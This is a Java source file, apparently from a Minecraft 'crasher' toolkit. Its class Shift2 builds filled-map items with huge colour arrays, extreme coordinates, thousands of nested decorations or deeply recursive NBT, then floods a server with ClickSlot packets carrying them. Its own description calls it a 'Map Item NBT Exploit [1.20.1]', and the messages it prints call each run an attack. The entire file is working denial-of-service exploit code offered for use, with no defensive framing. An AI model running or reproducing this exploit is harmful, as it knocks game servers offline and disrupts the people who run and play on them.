package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import org.jetbrains.annotations.NotNull;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;

public class Shift2 implements Crasher {
    private static final String METHOD_NAME = "Shift2";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int mapSize = Integer.parseInt(args[3]);
        String mode = args[4].toLowerCase();
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        ItemStack mapStack = switch (mode) {
            case "color" -> createColorMap(mapSize);
            case "deco" -> createDecorationMap(mapSize);
            default -> createRecursiveMap(mapSize);
        };

        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 0, 0, SlotActionType.QUICK_MOVE, mapStack, new Int2ObjectOpenHashMap<>()));

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private @NotNull ItemStack createColorMap(int size) {
        ItemStack map = new ItemStack(Items.FILLED_MAP);
        NbtCompound tag = new NbtCompound();
        NbtCompound mapData = new NbtCompound();
        byte[] colors = new byte[Math.min(size, 2097152)];
        for (int i = 0; i < colors.length; i++) colors[i] = (byte) (i % 256);
        mapData.putByteArray("colors", colors);
        mapData.putInt("xCenter", Integer.MAX_VALUE);
        mapData.putInt("zCenter", Integer.MAX_VALUE);
        tag.put("map", mapData);
        map.setNbt(tag);
        return map;
    }

    private @NotNull ItemStack createDecorationMap(int count) {
        ItemStack map = new ItemStack(Items.FILLED_MAP);
        NbtCompound tag = new NbtCompound();
        NbtCompound mapData = new NbtCompound();
        NbtList decorations = new NbtList();
        for (int i = 0; i < count; i++) {
            NbtCompound deco = new NbtCompound();
            deco.putString("id", "marker_" + i);
            deco.putString("type", "frame");
            deco.putDouble("x", Double.MAX_VALUE);
            deco.putDouble("z", Double.MAX_VALUE);
            NbtList children = new NbtList();
            children.add(deco.copy());
            deco.put("children", children);
            decorations.add(deco);
        }
        mapData.put("decorations", decorations);
        tag.put("map", mapData);
        map.setNbt(tag);
        return map;
    }

    private @NotNull ItemStack createRecursiveMap(int depth) {
        ItemStack map = new ItemStack(Items.FILLED_MAP);
        NbtCompound current = map.getOrCreateNbt();
        for (int i = 0; i < depth; i++) {
            NbtCompound newLevel = new NbtCompound();
            newLevel.put("nested", current.copy());
            current = newLevel;
        }
        map.getOrCreateNbt().put("RecursiveData", current);
        return map;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[1000], size[1], mode[deco]"; }
    @Override public String getDescription() { return "Map Item NBT Exploit [1.20.1]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Mode", OptionType.LIST, new String[]{"color","deco","recursive"})
        );
    }
}
